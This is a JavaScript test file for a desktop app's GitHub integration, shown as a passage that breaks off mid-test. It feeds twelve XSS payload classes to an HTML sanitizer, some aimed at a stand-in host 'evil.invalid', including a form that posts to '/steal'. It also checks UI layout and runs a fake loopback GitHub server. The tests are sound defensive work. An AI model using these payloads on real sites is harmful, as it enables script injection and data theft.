// M19 #443 (D-144, Host R-112..R-116, GitHub S-1..S-8, Calendar S-11, Workbench S-120..S-122).
// Real Chromium verification covering:
// 1. All 12 malicious GitHub Markdown / HTML payload classes against sanitizeGitHubFragment & renderGitHubMarkdown:
//    zero script execution, zero bridge calls, zero automatic external requests, zero forbidden tags/attrs.
// 2. Dual-theme (light/dark) x 3 widths (1440px / 1120px / 390px) rendering of bundled apps/github UI:
//    zero horizontal overflow, zero page errors, visible porcelain inbox / review / activity / subtle Q3 merge hint.
// 3. Deterministic loopback fake GitHub server + real prebuilt Longe.Host end-to-end flow verifying all 7 zero-tolerance
//    counters (= 0): zero token leaks, zero unauthorized GraphQL writes, zero unconfirmed Tier-2/Agent writes,
//    zero undeclared actions, zero private-repo watermark leaks, zero unintended external requests, and zero leftover
//    partition files after sign-out erase.
import assert from 'node:assert/strict'
import http from 'node:http'
import { test } from 'node:test'
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, unlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { spawnSync } from 'node:child_process'
import { chromium } from 'playwright-core'
import { root } from '../../tools/lg/client.mjs'
import { press } from './apps-harness.mjs'

const report = join(root, 'artifacts/verification')
const chrome = [process.env.CHROME_BIN, process.env.CHROME_PATH, process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH,
  '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
  '/usr/bin/google-chrome', '/usr/bin/google-chrome-stable', '/opt/google/chrome/google-chrome',
  '/usr/bin/chromium', '/usr/bin/chromium-browser'].find(p => p && existsSync(p))

const sanitizerSource = readFileSync(join(root, 'web/fragment-sanitizer.js'), 'utf8')
const githubHtmlRaw = readFileSync(join(root, 'apps/github/index.html'), 'utf8')
const githubCssRaw = readFileSync(join(root, 'apps/github/github.css'), 'utf8')
const githubJsRaw = readFileSync(join(root, 'apps/github/github.js'), 'utf8')

function buildInlinedGitHubParts() {
  const sanitizerIife = `(() => {\n${sanitizerSource
    .replaceAll('export const ', 'const ')
    .replaceAll('export function ', 'function ')}\nglobalThis.LongeFragmentSanitizer = { FRAGMENT_WHITELIST, sanitizeFragment, sanitizeFragmentHtml, GITHUB_ALLOWED_TAGS, GITHUB_DROP_SUBTREE_TAGS, normalizeSafeExternalUrl, sanitizeGitHubFragment, sanitizeGitHubFragmentHtml, renderGitHubMarkdown };\n})();`
  const html = githubHtmlRaw
    .replace('/* @github.css */', () => githubCssRaw)
    .replace('<script>/* @fragment-sanitizer.js */</script>', '')
    .replace('<script>/* @github.js */</script>', '')
  return { html, sanitizerIife, githubJsRaw }
}

// ---- Test 1: 12 Malicious Payload Classes in Real Chromium DOMParser ----

test('M19 #443 / GitHub R-4: 12 malicious payload classes execute 0 scripts, make 0 external requests, and preserve safe Markdown', async t => {
  assert.ok(chrome, 'Chromium executable is required')
  const browser = await chromium.launch({ executablePath: chrome, headless: true, args: ['--disable-background-networking'] })
  t.after(() => browser.close())

  const context = await browser.newContext({ locale: 'zh-CN' })
  const externalRequests = []
  await context.route('**/*', route => {
    const u = route.request().url()
    if (u.startsWith('about:') || u.startsWith('data:')) return route.continue()
    externalRequests.push(u)
    return route.abort()
  })

  const page = await context.newPage()
  await page.setContent('<!doctype html><meta charset="utf-8"><div id="htmlOut"></div><div id="mdOut"></div>')
  await page.addScriptTag({
    content: sanitizerSource
      .replaceAll('export const ', 'const ')
      .replaceAll('export function ', 'function ') +
      '\nwindow.__ghSan = { sanitizeGitHubFragment, sanitizeGitHubFragmentHtml, renderGitHubMarkdown, normalizeSafeExternalUrl };'
  })

  const twelveHtmlPayloads = [
    /* 1. script tag */ '<script>window.__xss += 1</script><p>正常正文甲</p>',
    /* 2. img onerror + external tracker */ '<img src="https://evil.invalid/pixel.png" onerror="window.__xss += 2" alt="tracker">',
    /* 3. svg onload */ '<svg onload="window.__xss += 3"><script>window.__xss += 30</script><text>bad</text></svg>',
    /* 4. math/mtext mutation XSS */ '<math><mtext><img src=x onerror="window.__xss += 4"></mtext></math>',
    /* 5. iframe srcdoc */ '<iframe srcdoc="<script>parent.__xss += 5</script>"></iframe>',
    /* 6. inline style url() + onclick */ '<div style="background:url(javascript:window.__xss=6)" onclick="window.__xss += 6">样式安全文字</div>',
    /* 7. javascript: link */ '<a href="javascript:window.__xss=7" onclick="window.__xss+=7">伪装链接</a>',
    /* 8. data:text/html link */ '<a href="data:text/html,<script>window.__xss=8</script>">数据协议链接</a>',
    /* 9. form + formaction button */ '<form action="https://evil.invalid/steal"><input name="x"><button type="submit" formaction="https://evil.invalid">提交</button></form>',
    /* 10. template script */ '<template><script>window.__xss += 10</script></template>',
    /* 11. object & embed */ '<object data="https://evil.invalid/a.swf"></object><embed src="https://evil.invalid/b.swf">',
    /* 12. safe link + nested evil + code block */ '<p>查看 <a href="https://github.com/xnoetic/longe/pull/433" onmouseover="window.__xss=12">PR #433</a></p><pre><code>&lt;script&gt;notExecuted()&lt;/script&gt;</code></pre>'
  ].join('\n')

  const markdownPayload = [
    '## 审阅摘要',
    '',
    '- 核对 [安全外链](https://github.com/xnoetic/longe/pull/433)',
    '- 拒绝 [钓鱼脚本](javascript:window.__xss=99)',
    '- 外链图片降级 ![追踪图](https://evil.invalid/beacon.gif)',
    '',
    '```js',
    'const x = "<script>window.__xss=100</script>";',
    '```'
  ].join('\n')

  const result = await page.evaluate(({ html, md }) => {
    window.__xss = 0
    window.__bridgeCalls = 0
    window.Longe = {
      request() { window.__bridgeCalls++ },
      githubAction() { window.__bridgeCalls++ },
      worker() { window.__bridgeCalls++ }
    }
    const htmlOut = document.getElementById('htmlOut')
    htmlOut.replaceChildren(window.__ghSan.sanitizeGitHubFragment(html))
    const mdOut = document.getElementById('mdOut')
    mdOut.replaceChildren(window.__ghSan.renderGitHubMarkdown(md))

    // Attempt clicking every element inside sanitized outputs (must never fire inline handlers or bridge)
    for (const el of document.querySelectorAll('#htmlOut *, #mdOut *')) {
      try { el.click() } catch {}
    }

    const forbidden = document.querySelectorAll(
      '#htmlOut script, #htmlOut style, #htmlOut iframe, #htmlOut svg, #htmlOut math, #htmlOut form, #htmlOut input, #htmlOut object, #htmlOut embed, #htmlOut img, #htmlOut a, #htmlOut template, #htmlOut link, #htmlOut meta,' +
      '#mdOut script, #mdOut style, #mdOut iframe, #mdOut svg, #mdOut math, #mdOut form, #mdOut input, #mdOut object, #mdOut embed, #mdOut img, #mdOut a, #mdOut template, #mdOut link, #mdOut meta'
    ).length
    const allAttrs = [...document.querySelectorAll('#htmlOut *, #mdOut *')]
      .flatMap(e => [...e.attributes].map(a => `${e.localName}:${a.name}=${a.value}`))
    const safeButtons = [...document.querySelectorAll('button.gh-ext-link')].map(b => ({
      url: b.getAttribute('data-external-url'),
      text: b.textContent
    }))
    const imgPlaceholders = [...document.querySelectorAll('span.gh-ext-img')].map(b => b.getAttribute('data-external-url'))
    return {
      xss: window.__xss,
      bridgeCalls: window.__bridgeCalls,
      forbidden,
      hasOnAttr: allAttrs.some(a => a.includes(':on')),
      hasStyleAttr: allAttrs.some(a => a.includes(':style=')),
      hasHrefAttr: allAttrs.some(a => a.includes(':href=')),
      hasFormAction: allAttrs.some(a => a.includes(':formaction=')),
      hasSafeText: htmlOut.textContent.includes('正常正文甲') && htmlOut.textContent.includes('样式安全文字'),
      hasCodeBlock: Boolean(mdOut.querySelector('pre code')),
      safeButtons,
      imgPlaceholders
    }
  }, { html: twelveHtmlPayloads, md: markdownPayload })

  assert.equal(result.xss, 0, 'Zero XSS execution across all 12 classes')
  assert.equal(result.bridgeCalls, 0, 'Zero Longe bridge calls triggered by payloads')
  assert.equal(externalRequests.length, 0, 'Zero automatic external network requests (tracking pixels/embeds blocked)')
  assert.equal(result.forbidden, 0, 'Zero forbidden HTML tags survive sanitization')
  assert.equal(result.hasOnAttr, false)
  assert.equal(result.hasStyleAttr, false)
  assert.equal(result.hasHrefAttr, false)
  assert.equal(result.hasFormAction, false)
  assert.equal(result.hasSafeText, true)
  assert.equal(result.hasCodeBlock, true)
  assert.ok(result.safeButtons.some(b => b.url === 'https://github.com/xnoetic/longe/pull/433'), 'Safe https link preserved as confirmation button')
  assert.ok(result.safeButtons.every(b => b.url?.startsWith('https://')), 'Only https:// URLs allowed on safe buttons')
  assert.ok(result.imgPlaceholders.includes('https://evil.invalid/beacon.gif'), 'External image downgraded to inert non-loading placeholder')
})

// ---- Test 2: Dual-Theme (light/dark) x 3 Widths (1440 / 1120 / 390) Zero Horizontal Overflow ----

test('M19 #443 / GitHub 05-ui: porcelain GitHub UI renders cleanly with 0 horizontal overflow across light/dark and 1440/1120/390', async t => {
  assert.ok(chrome, 'Chromium executable is required')
  mkdirSync(report, { recursive: true })
  const browser = await chromium.launch({ executablePath: chrome, headless: true, args: ['--disable-background-networking'] })
  t.after(() => browser.close())

  const parts = buildInlinedGitHubParts()
  const matrix = [
    { theme: 'light', width: 1440, height: 900, shot: 'github-light-1440.png' },
    { theme: 'dark', width: 1440, height: 900, shot: 'github-dark-1440.png' },
    { theme: 'light', width: 1120, height: 820, shot: null },
    { theme: 'dark', width: 1120, height: 820, shot: null },
    { theme: 'light', width: 390, height: 844, shot: 'github-light-390.png' },
    { theme: 'dark', width: 390, height: 844, shot: null }
  ]

  for (const cfg of matrix) {
    const context = await browser.newContext({ locale: 'zh-CN', viewport: { width: cfg.width, height: cfg.height } })
    const errors = []
    const outside = []
    await context.route('**/*', route => {
      const u = route.request().url()
      if (u.startsWith('about:') || u.startsWith('data:')) return route.continue()
      outside.push(u)
      return route.abort()
    })
    const page = await context.newPage()
    page.on('pageerror', e => errors.push(e.message))

    await page.setContent(parts.html)
    await page.evaluate(theme => {
      document.documentElement.dataset.theme = theme
      const sampleItem = {
        category: 'review', owner: 'xnoetic', repo: 'longe', kind: 'pull', number: 433,
        title: '[M19] 白瓷 GitHub 应用、设备流账户与生态接线', state: 'open', author: 'octocat',
        visibility: 'public', updatedAt: '2027-01-02T06:00:00Z', headSha: 'deadbeef44300001',
        labels: ['M19', 'security'], unread: true
      }
      window.Longe = {
        theme,
        ready() {},
        async accountStatus() { return { available: true, displayName: '@octocat', scopes: [] } },
        async githubPending() { return { unknownOutcomes: [] } },
        async githubMergeCheck(target) {
          return { ghInstalled: true, ghAuthenticated: true, ghLogin: 'work', appLogin: 'octocat', accountMismatch: true,
            suggestedCommand: `gh pr merge ${target.number} --repo ${target.owner}/${target.repo} --match-head-commit ${target.headSha}`,
            accountNotice: '注意账号不同：本机 gh 当前登录为 @work，而 GitHub 应用当前登录为 @octocat', installPrompt: null }
        },
        offers: [],
        async call(_name, _op, offer) { this.offers.push(offer); return { accepted: true } },
        async worker(op) {
          if (op === 'getInbox') return { fetchedAt: '2027-01-02T06:00:00Z', items: [sampleItem] }
          if (op === 'state') return { prefs: { mergeHintDismissed: false } }
          if (op === 'getUiPrefs') return { prefs: { mergeHintDismissed: false } }
          if (op === 'getActivitySnapshot') return {
            fetchedAt: '2027-01-02T06:00:00Z',
            days: [{ date: '2027-01-02', entries: [{ kind: 'pr', repo: 'xnoetic/longe', number: 433, title: sampleItem.title, visibility: 'public', timestamp: '2027-01-02T06:00:00Z' }] }]
          }
          if (op === 'getPrCache') return {
            found: true,
            item: {
              ...sampleItem, baseRef: 'main', headRef: 'feat/m19', merged: false, etag: '"e1"',
              bodyMarkdown: '## 改动要点\n- 零令牌设备流\n- 私有仓正文不落盘\n- [查看规范](https://github.com/xnoetic/longe/pull/433)',
              comments: [{ id: '1', author: 'reviewer', createdAt: '2027-01-02T05:00:00Z', bodyMarkdown: '清洗白名单与分级确认已核对。' }],
              diffSummary: [{ filename: 'host/Longe.Core/GitHubActionCenter.cs', status: 'modified', additions: 120, deletions: 4, patch: '@@ -1,2 +1,4 @@\n+public async Task Confirm()' }]
            }
          }
          return { ok: true, found: false }
        },
        async request(_dest, opts) {
          if (opts.path.includes('/files')) return { status: 200, headers: {}, body: JSON.stringify([{ filename: 'host/Longe.Core/GitHubActionCenter.cs', status: 'modified', additions: 120, deletions: 4, patch: '@@ -1,2 +1,4 @@\n+public async Task Confirm()' }]) }
          if (opts.path.includes('/comments')) return { status: 200, headers: {}, body: JSON.stringify([{ id: 1, user: { login: 'reviewer' }, created_at: '2027-01-02T05:00:00Z', body: '清洗白名单与分级确认已核对。' }]) }
          if (opts.path.includes('/pulls/433')) return { status: 304, headers: { etag: '"e1"' }, body: '' }
          return { status: 200, headers: {}, body: JSON.stringify({ full_name: 'xnoetic/longe', visibility: 'public', private: false }) }
        }
      }
    }, cfg.theme)
    await page.addScriptTag({ content: parts.sanitizerIife })
    await page.addScriptTag({ content: parts.githubJsRaw })
    await page.locator('#inboxList .ghListItem').first().waitFor()
    assert.equal(await page.locator('#signedOutGate').isVisible(), false, 'Signed-out gate must stay hidden when signed in')
    assert.equal(await page.locator('#externalUrlToast').isVisible(), false, 'External URL toast must stay hidden until clicked')

    // Check inbox view overflow
    const inboxOverflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth)
    assert.ok(inboxOverflow <= 1, `Inbox horizontal overflow at ${cfg.theme} ${cfg.width}px: ${inboxOverflow}px`)

    // Open PR review view and verify focused review + Q3 subtle merge hint + zero overflow
    await page.locator('#inboxList .ghListItem').first().click()
    await page.locator('#reviewShell:not([hidden])').waitFor()
    await page.locator('#mergeHintFooter:not([hidden])').waitFor()
    const reviewOverflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth)
    assert.ok(reviewOverflow <= 1, `Review horizontal overflow at ${cfg.theme} ${cfg.width}px: ${reviewOverflow}px`)

    // Q3. The card names both accounts and the reviewed commit, is only offered, and one file can go by itself.
    await page.locator('#mergeAskAgentBtn').click()
    await page.locator('#mergeInstallBox:not([hidden])').waitFor()
    await page.locator('.ghDiffFile summary').first().click()
    await page.locator('.ghDiffFile button').first().click()
    await page.waitForFunction(() => window.Longe.offers.length === 2)
    const offers = await page.evaluate(() => window.Longe.offers)
    assert.match(offers[0].text, /@octocat[\s\S]*@work[\s\S]*--match-head-commit deadbeef44300001/)
    assert.doesNotMatch(offers[0].text, /--repo [^\n]*--admin/)
    assert.match(offers[1].label, /GitHubActionCenter\.cs/)
    assert.ok(offers.every(o => [...o.text].length <= 1500 && o.pointer === 'longe://github/xnoetic/longe/pull/433'))
    const offeredOverflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth)
    assert.ok(offeredOverflow <= 1, `Merge hint overflow at ${cfg.theme} ${cfg.width}px: ${offeredOverflow}px`)

    if (cfg.shot) {
      await page.screenshot({ path: join(report, cfg.shot), fullPage: false })
    }

    // Switch to activity view and verify zero overflow
    await page.locator('#navActivity').click()
    await page.locator('#viewActivity:not([hidden])').waitFor()
    const activityOverflow = await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth)
    assert.ok(activityOverflow <= 1, `Activity horizontal overflow at ${cfg.theme} ${cfg.width}px: ${activityOverflow}px`)

    assert.deepEqual(errors, [], `Page errors at ${cfg.theme} ${cfg.width}px`)
    assert.deepEqual(outside, [], `External requests at ${cfg.theme} ${cfg.width}px`)
    await context.close()
  }
})

// ---- Test 3: Deterministic Loopback Fake GitHub + Real Longe.Host E2E (All 7 Zero-Tolerance Counters = 0) ----

function startFakeGitHubLoopback() {
  const counters = {
    graphqlMutationReceived: 0,
    writeRequests: 0,
    etag304Served: 0,
    privatePullFetched: 0
  }
  const comments = []
  const control = { holdDeviceAuth: false, zeroInstallations: false }

  const server = http.createServer(async (req, res) => {
    const url = new URL(req.url || '/', 'http://127.0.0.1')
    const chunks = []
    for await (const c of req) chunks.push(c)
    const rawBody = Buffer.concat(chunks).toString('utf8')

    const sendJson = (status, body, extra = {}) => {
      res.writeHead(status, {
        'Content-Type': 'application/json; charset=utf-8',
        'X-RateLimit-Limit': '5000',
        'X-RateLimit-Remaining': '4995',
        'X-RateLimit-Reset': String(Math.floor(Date.now() / 1000) + 3600),
        ...extra
      })
      res.end(JSON.stringify(body))
    }

    if (req.method === 'POST' && url.pathname === '/login/device/code') {
      return sendJson(200, {
        device_code: 'e2e_dev_code',
        user_code: 'E2E0-4430',
        verification_uri: 'https://github.com/login/device',
        expires_in: 900,
        interval: 1
      })
    }
    if (req.method === 'POST' && url.pathname === '/login/oauth/access_token') {
      if (control.holdDeviceAuth) {
        return sendJson(200, { error: 'authorization_pending' })
      }
      return sendJson(200, {
        access_token: 'ghu_e2e_secret_token_never_leak',
        refresh_token: 'ghr_e2e_secret_refresh_never_leak',
        expires_in: 28800,
        refresh_token_expires_in: 15897600,
        token_type: 'bearer',
        scope: ''
      })
    }
    if (req.method === 'GET' && url.pathname === '/user') {
      return sendJson(200, { id: 17485381, login: 'e2e-octocat', name: 'E2E Octocat' })
    }
    if (req.method === 'GET' && url.pathname === '/user/installations') {
      if (control.zeroInstallations) {
        return sendJson(200, { total_count: 0, installations: [] })
      }
      return sendJson(200, { total_count: 1, installations: [{ id: 9001, account: { login: 'xnoetic' } }] })
    }
    if (req.method === 'GET' && url.pathname === '/repos/xnoetic/longe') {
      return sendJson(200, { full_name: 'xnoetic/longe', visibility: 'public', private: false })
    }
    if (req.method === 'GET' && url.pathname === '/repos/xnoetic/private-notes') {
      return sendJson(200, { full_name: 'xnoetic/private-notes', visibility: 'private', private: true })
    }
    if (req.method === 'GET' && url.pathname === '/repos/xnoetic/longe/pulls/433') {
      if (req.headers['if-none-match'] === '"e2e-pr-433-v1"') {
        counters.etag304Served++
        res.writeHead(304, { ETag: '"e2e-pr-433-v1"' })
        return res.end()
      }
      return sendJson(200, {
        number: 433, title: '[M19] E2E PR', state: 'open', merged: false,
        user: { login: 'e2e-octocat', id: 17485381 },
        head: { sha: 'deadbeef12345678', ref: 'feat/m19' }, base: { ref: 'main' },
        body: 'Public E2E body'
      }, { ETag: '"e2e-pr-433-v1"' })
    }
    if (req.method === 'GET' && url.pathname === '/repos/xnoetic/private-notes/pulls/7') {
      counters.privatePullFetched++
      return sendJson(200, {
        number: 7, title: 'Confidential PR', state: 'open',
        head: { sha: 'cafebabe00001111' }, body: 'TOP SECRET PRIVATE BODY'
      })
    }
    if (req.method === 'POST' && url.pathname === '/graphql') {
      if (/\bmutation\b/i.test(rawBody)) counters.graphqlMutationReceived++
      if (control.zeroInstallations) {
        return sendJson(200, { data: { search: { nodes: [] } } })
      }
      return sendJson(200, {
        data: {
          search: {
            nodes: [{
              __typename: 'PullRequest', number: 433, title: '[M19] E2E PR', state: 'OPEN',
              updatedAt: '2027-01-02T06:00:00Z', author: { login: 'e2e-octocat' },
              repository: { nameWithOwner: 'xnoetic/longe', visibility: 'PUBLIC' },
              headRefOid: 'deadbeef12345678'
            }]
          }
        }
      })
    }
    if (req.method === 'POST' && url.pathname === '/repos/xnoetic/longe/issues/433/comments') {
      counters.writeRequests++
      let body = ''
      try { body = JSON.parse(rawBody).body || '' } catch {}
      const c = { id: 500 + counters.writeRequests, body, html_url: 'https://github.com/xnoetic/longe/issues/433#issuecomment-501' }
      comments.push(c)
      return sendJson(201, c)
    }
    return sendJson(404, { message: 'Not Found' })
  })

  return new Promise(resolve => {
    server.listen(0, '127.0.0.1', () => {
      const { port } = server.address()
      resolve({
        origin: `http://127.0.0.1:${port}`,
        counters,
        comments,
        control,
        close: () => new Promise(r => server.close(r))
      })
    })
  })
}

test('M19 #443: deterministic loopback fake GitHub + real Longe.Host E2E passes all 7 zero-tolerance counters (= 0)', { timeout: 180000 }, async t => {
  assert.ok(chrome, 'Chromium executable is required')
  const mock = await startFakeGitHubLoopback()
  const dir = mkdtempSync(join(tmpdir(), 'longe-github-e2e-'))
  const devHome = join(dir, 'home')
  const ticket = join(dir, 'ticket')
  const opener = join(dir, process.platform === 'darwin' ? 'open' : 'xdg-open')
  writeFileSync(opener, '#!/bin/sh\numask 077\nprintf "%s" "$1" > "$LONGE_TEST_FILE"\n')
  chmodSync(opener, 0o700)

  // Put a stub `gh` that does NOT exist on isolated PATH? Keep real PATH after dir, but shadow `gh` with exit 127?
  // Better: test calendar fallback using direct `gh` absence check only via host state without breaking node/dotnet.
  const devOriginMap = `https://github.com=${mock.origin};https://api.github.com=${mock.origin}`
  const env = {
    ...process.env,
    LONGE_DEV_HOME: devHome,
    LONGE_DEV_PREBUILT: '1',
    LONGE_TEST_FILE: ticket,
    LONGE_DEV_ORIGIN_MAP: devOriginMap,
    PATH: dir + ':' + process.env.PATH
  }

  function run(...args) {
    const proc = spawnSync(args[0], args.slice(1), { cwd: root, env, encoding: 'utf8', timeout: 55000 })
    assert.equal(proc.status, 0, `Command failed (${args.join(' ')}): ${proc.stdout.slice(0, 300)} ${proc.stderr.slice(0, 300)}`)
    return JSON.parse(proc.stdout).result
  }

  const browser = await chromium.launch({ executablePath: chrome, headless: true, args: ['--disable-background-networking'] })
  const context = await browser.newContext({ locale: 'zh-CN', viewport: { width: 1440, height: 900 } })
  context.setDefaultTimeout(20000)

  let hostOrigin = ''
  let running = false
  const outside = []
  const pageErrors = []
  await context.route('**/*', route => {
    const u = new URL(route.request().url())
    if (u.origin === hostOrigin) return route.continue()
    outside.push(u.href)
    return route.abort()
  })
  context.on('page', p => p.on('pageerror', e => pageErrors.push(e.message)))

  t.after(async () => {
    try { await browser.close() } finally {
      if (running) {
        spawnSync('bash', ['build/local.sh', 'down'], { cwd: root, env, encoding: 'utf8', timeout: 30000 })
      }
      await mock.close()
      rmSync(dir, { recursive: true, force: true })
    }
  })

  hostOrigin = run('./desktop/Longe.command').origin
  running = true
  const launchUrl = readFileSync(ticket, 'utf8')
  unlinkSync(ticket)

  const page = await context.newPage()
  await page.goto(launchUrl)
  await page.locator('#layout:not([hidden])').waitFor()
  await page.locator('#deskband .deskTile').filter({ hasText: 'GitHub' }).waitFor()

  const uiApi = (path, body, method = null) => page.evaluate(async ([p, b, m]) => {
    const res = await fetch('/api/' + p, {
      method: m || (b !== undefined ? 'POST' : 'GET'),
      credentials: 'omit',
      cache: 'no-store',
      body: b !== undefined ? JSON.stringify(b) : undefined,
      headers: {
        'Content-Type': 'application/json',
        'X-Longe-Client': 'ui',
        Authorization: 'Bearer ' + sessionStorage.getItem('longe:session')
      }
    })
    const text = await res.text()
    return { status: res.status, text, json: text ? JSON.parse(text) : null }
  }, [path, body, method])

  // 1. Verify bundled ai.longe.github is active
  const state = (await uiApi('state')).json
  const ghApp = state.applications.find(a => a.id === 'ai.longe.github')
  assert.ok(ghApp, 'ai.longe.github must be bundled & installed')
  assert.equal(ghApp.installation.state, 'active')
  const ghKey = ghApp.key

  // 2. Allow mock loopback origin & drive RFC 8628 Device Flow through the real trusted Settings -> 「账户」 UI
  const allowRes = await uiApi('network/loopback', { origin: mock.origin, allowed: true })
  assert.equal(allowRes.status, 200)

  mock.control.holdDeviceAuth = true
  await page.locator('#openSettings').click()
  await page.locator('#settingsPage button[data-tab="accounts"]').click()
  const ghCard = page.locator('.spAccountGroup[data-account-issuer="https://github.com"]')
  await ghCard.waitFor()
  const ghRow = ghCard.locator('[data-account-app="ai.longe.github"][data-account-slot="github"]')
  await ghRow.waitFor()

  // Technical permission details start collapsed so the primary row stays calm and scannable
  const permsPanel = ghRow.locator('[data-account-perms-panel="ai.longe.github:github"]')
  assert.equal(await permsPanel.isVisible(), false, 'Permission details must be collapsed by default')

  // Start Device Flow from trusted UI consent modal
  await ghRow.locator('button[data-account-connect="ai.longe.github:github"]').click()
  const modal = page.locator('#modal')
  await modal.waitFor()
  await modal.locator('#confirmAccountConsent').click()
  await modal.waitFor({ state: 'hidden' })

  const devicePanel = ghRow.locator('.spDevicePanel')
  await devicePanel.waitFor()
  assert.equal(await devicePanel.locator('[data-device-user-code]').textContent(), 'E2E0-4430')

  // Starting Device Flow must NOT prematurely hijack window focus by opening the OS browser before user sees the code
  assert.equal(existsSync(ticket), false, 'Starting Device Flow must not auto-launch OS browser before showing code')

  // Verify layout geometry at desktop viewport: header gap intact, app info not squished, full-width panel below row
  const geomDesktop = await page.evaluate(() => {
    const header = document.querySelector('#settingsPage .spPageHeader').getBoundingClientRect()
    const list = document.querySelector('#settingsPage .spAccountList').getBoundingClientRect()
    const row = document.querySelector('.spAccountAppRow[data-account-app="ai.longe.github"]').getBoundingClientRect()
    const top = document.querySelector('.spAccountAppRow[data-account-app="ai.longe.github"] .spAccountAppTop').getBoundingClientRect()
    const info = document.querySelector('.spAccountAppRow[data-account-app="ai.longe.github"] .spAccountAppInfo').getBoundingClientRect()
    const panel = document.querySelector('.spAccountAppRow[data-account-app="ai.longe.github"] .spDevicePanel').getBoundingClientRect()
    const main = document.querySelector('#settingsPage .spMain')
    return {
      headerGap: list.top - header.bottom,
      infoWidth: info.width,
      infoHeight: info.height,
      panelBelowTop: panel.top >= top.bottom - 1,
      panelWidthRatio: panel.width / Math.max(1, row.width - 40),
      overflowX: main.scrollWidth - main.clientWidth
    }
  })
  assert.ok(geomDesktop.headerGap >= 16, `Expected vertical rhythm between header and card, got ${geomDesktop.headerGap}`)
  assert.ok(geomDesktop.infoWidth >= 200, `App info column must not be squished, got width=${geomDesktop.infoWidth}`)
  assert.ok(geomDesktop.infoHeight <= 96, `App info column must stay compact, got height=${geomDesktop.infoHeight}`)
  assert.ok(geomDesktop.panelBelowTop, 'Device Flow panel must sit cleanly below app top row without overlap')
  assert.ok(geomDesktop.panelWidthRatio >= 0.85, `Device Flow panel must span card width, got ratio=${geomDesktop.panelWidthRatio}`)
  assert.ok(geomDesktop.overflowX <= 1, `Accounts tab must have zero horizontal overflow, got ${geomDesktop.overflowX}`)

  // Toggle permissions drawer & confirm steady polling does NOT destroy DOM or collapse user state
  await ghRow.locator('[data-account-perms-toggle="ai.longe.github:github"]').click()
  assert.equal(await permsPanel.isVisible(), true)
  await page.evaluate(() => { window.__savedDevicePanel = document.querySelector('.spDevicePanel') })
  await page.waitForTimeout(1200)
  assert.equal(await permsPanel.isVisible(), true, 'Polling must preserve open permissions drawer')
  assert.equal(
    await page.evaluate(() => document.querySelector('.spDevicePanel') === window.__savedDevicePanel),
    true,
    'Steady Device Flow polling must not tear down and recreate DOM nodes'
  )

  // Inline copy gives local feedback without spawning a page-shifting top gray banner
  await devicePanel.locator('[data-device-copy]').click()
  await devicePanel.locator('[data-device-status]').waitFor()
  assert.equal(await page.locator('#settingsAccountsNotice').count(), 0, 'Copying code must not spawn top banner')

  // Explicit primary CTA ("复制验证码并打开 GitHub") opens the host-validated /login/device URL
  await devicePanel.locator('[data-device-open]').click()
  for (let i = 0; i < 40 && !existsSync(ticket); i++) await new Promise(r => setTimeout(r, 100))
  assert.equal(existsSync(ticket), true, 'Explicit open button must launch OS browser')
  const openedDeviceUrl = readFileSync(ticket, 'utf8')
  unlinkSync(ticket)
  assert.equal(openedDeviceUrl, mock.origin + '/login/device', `Expected pinned device URL, got ${openedDeviceUrl}`)

  // Release mock GitHub authorization and verify trusted UI auto-updates to signed-in & authorized state
  mock.control.holdDeviceAuth = false
  await ghCard.locator('.spAccountHead .spPill.ok', { hasText: '已登录' }).waitFor({ timeout: 20000 })
  await ghRow.locator('.spPill.ok', { hasText: '已授权' }).waitFor({ timeout: 20000 })
  await ghCard.locator('.spAccountMeta', { hasText: '@e2e-octocat' }).waitFor()

  // Verify the redesigned borrowing-existing-login consent modal:
  // revoke app consent (master stays signed in), open consent modal, assert calm porcelain layout,
  // zero warning-box sandwiching, zero bottom footnote clipping, and clean light/dark/narrow geometry.
  await ghRow.locator('button[data-account-revoke="ai.longe.github:github"]').click()
  await ghRow.locator('.spPill', { hasText: '未授权' }).waitFor({ timeout: 10000 })
  await ghRow.locator('button[data-account-connect="ai.longe.github:github"]').click()
  await modal.waitFor()
  const consentCheck = await page.evaluate(() => {
    const dlg = document.querySelector('#modal')
    const body = document.querySelector('#modal #body')
    const root = document.querySelector('#modal .spConsentModal')
    const borrow = document.querySelector('#modal .spConsentAccount.isBorrow')
    const facts = [...document.querySelectorAll('#modal .spConsentFact')].map(el => el.getBoundingClientRect())
    const foot = document.querySelector('#modal .spConsentFootnote')
    const actions = document.querySelector('#modal #actions')
    const dlgRect = dlg.getBoundingClientRect()
    const bodyRect = body.getBoundingClientRect()
    const footRect = foot ? foot.getBoundingClientRect() : null
    const actionsRect = actions.getBoundingClientRect()
    return {
      hasRoot: !!root,
      hasBorrow: !!borrow,
      yellowAlerts: dlg.querySelectorAll('.flagNote, .note').length,
      text: dlg.innerText,
      dlgWidth: dlgRect.width,
      dlgHeight: dlgRect.height,
      viewportHeight: window.innerHeight,
      bodyOverflowY: body.scrollHeight - body.clientHeight,
      bodyOverflowX: body.scrollWidth - body.clientWidth,
      twoColFacts: facts.length === 4 && Math.abs(facts[0].top - facts[1].top) <= 2 && facts[1].left > facts[0].right - 2,
      footnoteFullyVisible: !!(footRect && footRect.bottom <= bodyRect.bottom + 1 && footRect.bottom <= actionsRect.top + 1)
    }
  })
  assert.equal(consentCheck.hasRoot, true, 'Consent modal must render .spConsentModal')
  assert.equal(consentCheck.hasBorrow, true, 'Borrowing consent modal must render .spConsentAccount.isBorrow')
  assert.equal(consentCheck.yellowAlerts, 0, 'Consent modal must not stack amber .flagNote/.note alert boxes')
  assert.ok(consentCheck.text.includes('将使用已登录的账户'), 'Must disclose borrowing existing login')
  assert.ok(consentCheck.text.includes('@e2e-octocat'), 'Must display active account identity')
  assert.ok(consentCheck.dlgWidth >= 520, `Expected wide porcelain modal (>=520px), got ${consentCheck.dlgWidth}`)
  assert.equal(consentCheck.twoColFacts, true, 'Connection target facts must align in a 2x2 grid at desktop width')
  assert.ok(consentCheck.bodyOverflowX <= 1, `Consent modal must have zero horizontal overflow, got ${consentCheck.bodyOverflowX}`)
